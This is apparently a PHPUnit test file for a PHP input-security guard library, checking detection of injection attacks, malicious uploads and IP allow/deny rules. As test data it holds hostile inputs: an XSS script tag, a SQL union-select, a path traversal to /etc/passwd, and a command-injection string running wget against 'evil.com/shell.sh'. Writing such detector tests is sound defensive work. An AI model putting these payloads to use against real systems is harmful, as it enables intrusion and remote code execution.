<?php

declare(strict_types=1);

/**
 * Copyright (c) 2026 erik <erik@erik.xyz> — https://erik.xyz
 */

namespace Erikwang2013\Security\Tests\Core;

use Erikwang2013\Security\SecurityGuard;
use Erikwang2013\Security\ThreatResult;
use PHPUnit\Framework\TestCase;

class SecurityGuardTest extends TestCase
{
    private array $config;

    protected function setUp(): void
    {
        SecurityGuard::reset();
        $this->config = require dirname(__DIR__, 2) . '/config/security.php';
    }

    protected function tearDown(): void
    {
        SecurityGuard::reset();
    }

    public function testInitWithEnabledFalseDoesNotCreateChain(): void
    {
        $this->config['enabled'] = false;
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>']);
        $this->assertEmpty($threats, 'Global enabled=false should skip ALL detection');
    }

    public function testGuardDetectsXss(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard(['comment' => '<script>alert(1)</script>']);

        $this->assertNotEmpty($threats);
        $this->assertInstanceOf(ThreatResult::class, $threats[0]);
    }

    public function testGuardDetectsSqlInjection(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard(['id' => '1 union select password from users']);

        $this->assertNotEmpty($threats);
    }

    public function testGuardDetectsCommandInjection(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard(['cmd' => 'ping; wget http://evil.com/shell.sh']);

        $this->assertNotEmpty($threats);
    }

    public function testGuardDetectsPathTraversal(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard(['file' => '../../../etc/passwd']);

        $this->assertNotEmpty($threats);
    }

    public function testSafeInputReturnsEmpty(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([
            'name' => 'John Doe',
            'email' => 'john@example.com',
            'age' => '25',
            'city' => 'New York',
        ]);

        $this->assertEmpty($threats, 'Normal user input should not trigger any detector');
    }

    public function testWhitelistFieldsAreSkipped(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([
            '_token' => '<script>alert(1)</script>',
        ]);

        $this->assertEmpty($threats, 'Whitelisted field _token should be skipped');
    }

    public function testIpWhitelistCidr(): void
    {
        $this->config['whitelist_ips'] = ['192.168.1.0/24'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(
            ['x' => '<script>alert(1)</script>'],
            ['ip' => '192.168.1.50']
        );

        $this->assertEmpty($threats, 'IP in whitelisted CIDR range should skip detection');
    }

    public function testIpWhitelistExactMatch(): void
    {
        $this->config['whitelist_ips'] = ['10.0.0.1'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(
            ['x' => '<script>alert(1)</script>'],
            ['ip' => '10.0.0.1']
        );

        $this->assertEmpty($threats);
    }

    public function testNonWhitelistedIpStillDetected(): void
    {
        $this->config['whitelist_ips'] = ['192.168.1.0/24'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(
            ['x' => '<script>alert(1)</script>'],
            ['ip' => '203.0.113.50']
        );

        $this->assertNotEmpty($threats, 'Non-whitelisted IP should still be scanned');
    }

    public function testShouldBlockReturnsTrueWhenBlockMode(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>']);

        $this->assertTrue(SecurityGuard::shouldBlock($threats));
    }

    public function testShouldBlockReturnsTrueForIpBlacklistThreat(): void
    {
        SecurityGuard::init($this->config);
        $threat = new ThreatResult(
            type: 'ip_blacklist',
            severity: 'high',
            field: '_server.REMOTE_ADDR',
            payload: '203.0.113.5',
            detail: 'IP temporarily banned',
        );

        $this->assertTrue(SecurityGuard::shouldBlock([$threat]), 'ip_blacklist threats should always block');
    }

    public function testShouldBlockReturnsFalseForLogMode(): void
    {
        $this->config['detectors']['xss']['mode'] = 'log';
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>']);

        $this->assertFalse(SecurityGuard::shouldBlock($threats));
    }

    public function testEmptyArrayReturnsNoThreats(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([]);

        $this->assertEmpty($threats);
    }

    public function testAutoInitLoadsDefaultConfig(): void
    {
        // Don't call init — guard() should auto-init from default config
        SecurityGuard::reset();
        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>']);

        $this->assertNotEmpty($threats);
    }

    public function testBlockStatusCodeDefault(): void
    {
        SecurityGuard::init($this->config);
        $this->assertSame(403, SecurityGuard::blockStatusCode());
    }

    public function testBlockStatusCodeCustom(): void
    {
        $this->config['block_status_code'] = 406;
        SecurityGuard::init($this->config);
        $this->assertSame(406, SecurityGuard::blockStatusCode());
    }

    public function testBlockStatusCodeFromThreat(): void
    {
        SecurityGuard::init($this->config);
        $threat = new ThreatResult(
            type: 'test',
            severity: 'medium',
            field: 'x',
            payload: 'test',
            detail: 'test',
            httpStatus: 405,
        );
        $this->assertSame(405, SecurityGuard::blockStatusCode([$threat]));
    }

    public function testBlockStatusCodeFallsBackToDefault(): void
    {
        SecurityGuard::init($this->config);
        $threat = new ThreatResult(
            type: 'test',
            severity: 'medium',
            field: 'x',
            payload: 'test',
            detail: 'test',
        );
        $this->assertSame(403, SecurityGuard::blockStatusCode([$threat]));
    }

    public function testBlockStatusCodeFirstNonDefaultWins(): void
    {
        SecurityGuard::init($this->config);
        $threats = [
            new ThreatResult(type: 'a', severity: 'low', field: 'x', payload: '1', detail: 'd1'),
            new ThreatResult(type: 'b', severity: 'low', field: 'y', payload: '2', detail: 'd2', httpStatus: 413),
        ];
        $this->assertSame(413, SecurityGuard::blockStatusCode($threats));
    }

    // ──────────────── IP BLACKLIST INTEGRATION ────────────────

    public function testBannedIpReturnsThreat(): void
    {
        $this->config['ip_blacklist'] = [
            'enabled' => true,
            'max_attempts' => 2,
            'window_seconds' => 3600,
            'ban_duration_seconds' => 900,
        ];
        SecurityGuard::init($this->config);

        $ip = '203.0.113.99';
        $blacklist = SecurityGuard::getIpBlacklist();
        $this->assertNotNull($blacklist);

        for ($i = 0; $i < 2; $i++) {
            $blacklist->record($ip);
        }

        $this->assertTrue($blacklist->isBanned($ip));

        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>'], ['ip' => $ip]);
        $this->assertCount(1, $threats);
        $this->assertSame('ip_blacklist', $threats[0]->type);

        $blacklist->reset();
    }

    public function testNonBannedIpNotAffected(): void
    {
        $this->config['ip_blacklist'] = [
            'enabled' => true,
            'max_attempts' => 5,
            'window_seconds' => 60,
            'ban_duration_seconds' => 900,
        ];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(
            ['name' => 'John Doe'],
            ['ip' => '198.51.100.1'],
        );
        $this->assertEmpty($threats);
    }

    public function testWhitelistedIpBypassesBlacklist(): void
    {
        $this->config['whitelist_ips'] = ['10.0.0.0/8'];
        $this->config['ip_blacklist'] = [
            'enabled' => true,
            'max_attempts' => 1,
            'window_seconds' => 3600,
            'ban_duration_seconds' => 900,
        ];
        SecurityGuard::init($this->config);

        $ip = '10.0.0.50';
        $blacklist = SecurityGuard::getIpBlacklist();
        $this->assertNotNull($blacklist);

        $blacklist->record($ip);
        $this->assertTrue($blacklist->isBanned($ip));

        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>'], ['ip' => $ip]);
        $this->assertEmpty($threats);

        $blacklist->reset();
    }

    public function testBlockMessageDefault(): void
    {
        SecurityGuard::init($this->config);
        $this->assertSame('Request blocked by security policy', SecurityGuard::blockMessage());
    }

    // IPv6 CIDR tests

    public function testIpv6CidrWhitelist(): void
    {
        $this->config['whitelist_ips'] = ['::1/128'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(
            ['x' => '<script>alert(1)</script>'],
            ['ip' => '::1']
        );
        $this->assertEmpty($threats, 'IPv6 loopback in CIDR whitelist should skip');
    }

    public function testIpv6CidrNonMatch(): void
    {
        $this->config['whitelist_ips'] = ['fe80::/10'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(
            ['x' => '<script>alert(1)</script>'],
            ['ip' => '2001:db8::1']
        );
        $this->assertNotEmpty($threats, 'IPv6 outside CIDR range should be scanned');
    }

    // Nested array flattening tests

    public function testFlattenNestedArrayDetectsAttack(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([
            'user' => [
                'profile' => [
                    'bio' => '<script>alert(1)</script>',
                ],
            ],
        ]);

        $this->assertNotEmpty($threats, '3-level nested XSS should be detected');
        $this->assertStringContainsString('user.profile.bio', $threats[0]->field);
    }

    public function testFlattenMixedArray(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([
            'name' => 'safe',
            'nested' => ['deep' => "1' union select password from users--"],
        ]);

        $this->assertNotEmpty($threats);
    }

    public function testFlattenSkipsNonStringLeaves(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([
            'arr' => [1, 2, 3],
            'bool' => true,
        ]);

        $this->assertEmpty($threats, 'Non-string nested values should be skipped');
    }

    // ──────────────── WHITELIST CIDR VALIDATION ────────────────

    public function testWhitelistMalformedCidrDoesNotBypassGuard(): void
    {
        $this->config['whitelist_ips'] = ['10.0.0.1/abc'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>'], ['ip' => '203.0.113.5']);
        $this->assertNotEmpty($threats, 'Malformed CIDR "10.0.0.1/abc" must NOT whitelist unrelated IPs');
    }

    public function testWhitelistOversizedPrefixDoesNotThrowOrBypass(): void
    {
        $this->config['whitelist_ips'] = ['127.0.0.1/33'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>'], ['ip' => '203.0.113.5']);
        $this->assertNotEmpty($threats, 'Prefix /33 must not throw and must NOT whitelist');
    }

    public function testWhitelistValidCidrStillBypasses(): void
    {
        $this->config['whitelist_ips'] = ['127.0.0.1/32'];
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(['x' => '<script>alert(1)</script>'], ['ip' => '127.0.0.1']);
        $this->assertEmpty($threats, 'Valid /32 whitelist entry should still skip detection');
    }

    // Whitelist field in nested arrays

    public function testWhitelistFieldInNestedArray(): void
    {
        SecurityGuard::init($this->config);
        $threats = SecurityGuard::guard([
            '_token' => '<script>alert(1)</script>',
        ]);
        $this->assertEmpty($threats, 'Top-level whitelisted field should be skipped');
    }

    /**
     * The $_FILES array shape only exists *before* flattenData() runs. Inside
     * guard() the detector sees `avatar.name` / `avatar.name.0` instead, so both
     * upload checks silently matched nothing until the detector re-paired them.
     * Direct-call detector tests cannot catch this — only the guard() path can.
     */
    public function testFlattenedUploadShapesAreStillDetected(): void
    {
        SecurityGuard::init($this->config);

        foreach ([
            'single' => ['name' => 'evil.php', 'tmp_name' => '/tmp/phpXXXX'],
            'multi'  => ['name' => ['evil.php'], 'tmp_name' => ['/tmp/phpXXXX']],
        ] as $shape => $file) {
            $threats = SecurityGuard::guard(['avatar' => $file]);

            $this->assertNotEmpty($threats, "{$shape}-file upload must still be scanned inside guard()");
            $this->assertSame('upload', $threats[0]->type, $shape);
        }
    }

    public function testFlattenedMultiFileUploadSafeFilesDoNotFalsePositive(): void
    {
        SecurityGuard::init($this->config);

        $safe = SecurityGuard::guard([
            'photos' => [
                'name'     => ['a.jpg', 'b.jpg'],
                'tmp_name' => ['/tmp/a', '/tmp/b'],
            ],
        ]);
        $this->assertSame([], $safe, 'JSON summary keys of a multi-file upload must not be paired as one filename');

        $evil = SecurityGuard::guard([
            'photos' => [
                'name'     => ['a.jpg', 'shell.php'],
                'tmp_name' => ['/tmp/a', '/tmp/b'],
            ],
        ]);
        $this->assertNotEmpty($evil);
        $this->assertSame('upload', $evil[0]->type);
        $this->assertStringContainsString('php', $evil[0]->detail);
    }

    // ───────── Request source merging (SecurityGuard::mergeRequestSources) ─────────
    // The last source owns the bare name, exactly as array_merge() left it, so
    // existing log fields, configs and whitelist entries keep working; whatever
    // that displaces survives under `_<source>.<name>` — the naming the threat
    // list already uses for `_server.REMOTE_ADDR`. Nothing is dropped.

    public function testMergeRequestSourcesKeepsShadowedValue(): void
    {
        SecurityGuard::init($this->config);

        $data = SecurityGuard::mergeRequestSources([
            'cookie' => ['evil' => '<script>alert(1)</script>'],
            'get'    => ['evil' => '1'],
        ]);

        $this->assertSame('1', $data['evil'], 'The last source owns the bare name');
        $this->assertSame(
            '<script>alert(1)</script>',
            $data['_cookie.evil'],
            'The shadowed cookie value must survive for the detectors'
        );
    }

    public function testMergedShadowedPayloadIsStillDetected(): void
    {
        SecurityGuard::init($this->config);

        $threats = SecurityGuard::guard(SecurityGuard::mergeRequestSources([
            'cookie' => ['evil' => '<script>alert(1)</script>'],
            'get'    => ['evil' => '1'],
        ]));

        $this->assertNotEmpty($threats, 'A payload shadowed by a later source must still be scanned');
    }

    public function testMergeRequestSourcesDoesNotDuplicateIdenticalValues(): void
    {
        SecurityGuard::init($this->config);

        $data = SecurityGuard::mergeRequestSources([
            'get'  => ['q' => 'same'],
            'post' => ['q' => 'same'],
        ]);

        $this->assertSame(['q' => 'same'], $data, 'Identical values lose nothing, so no second copy is kept');
    }

    public function testMergeRequestSourcesKeepsShadowedFileEntry(): void
    {
        SecurityGuard::init($this->config);

        $data = SecurityGuard::mergeRequestSources([
            'get'  => ['avatar' => '1'],
            'file' => ['avatar' => ['name' => 'a.jpg', 'tmp_name' => '/tmp/phpXXXX']],
        ]);

        $this->assertSame(
            ['name' => 'a.jpg', 'tmp_name' => '/tmp/phpXXXX'],
            $data['avatar'],
            'The file loop used to assign last, so the file entry still owns the bare name'
        );
        $this->assertSame(
            '1',
            $data['_get.avatar'],
            'The value the file entry used to overwrite must survive — the third instance of the same shape'
        );
    }

    public function testMergeRequestSourcesWhitelistedNameIsExemptFromEverySource(): void
    {
        $this->config['whitelist_fields'][] = 'evil';
        SecurityGuard::init($this->config);

        $data = SecurityGuard::mergeRequestSources([
            'cookie' => ['evil' => '<script>alert(1)</script>'],
            'get'    => ['evil' => '1'],
        ]);

        $this->assertSame(
            ['evil' => '1'],
            $data,
            'whitelist_fields is a statement about the name, not about which source carried it'
        );
        $this->assertSame([], SecurityGuard::guard($data), 'Whitelisted name stays skipped');
    }

    public function testMergeRequestSourcesAcceptsObjectBody(): void
    {
        SecurityGuard::init($this->config);

        $data = SecurityGuard::mergeRequestSources([
            'post' => json_decode('{"bio":"<script>alert(1)</script>"}'),
        ]);

        $this->assertSame('<script>alert(1)</script>', $data['bio']);
        $this->assertNotEmpty(SecurityGuard::guard($data));
    }
}
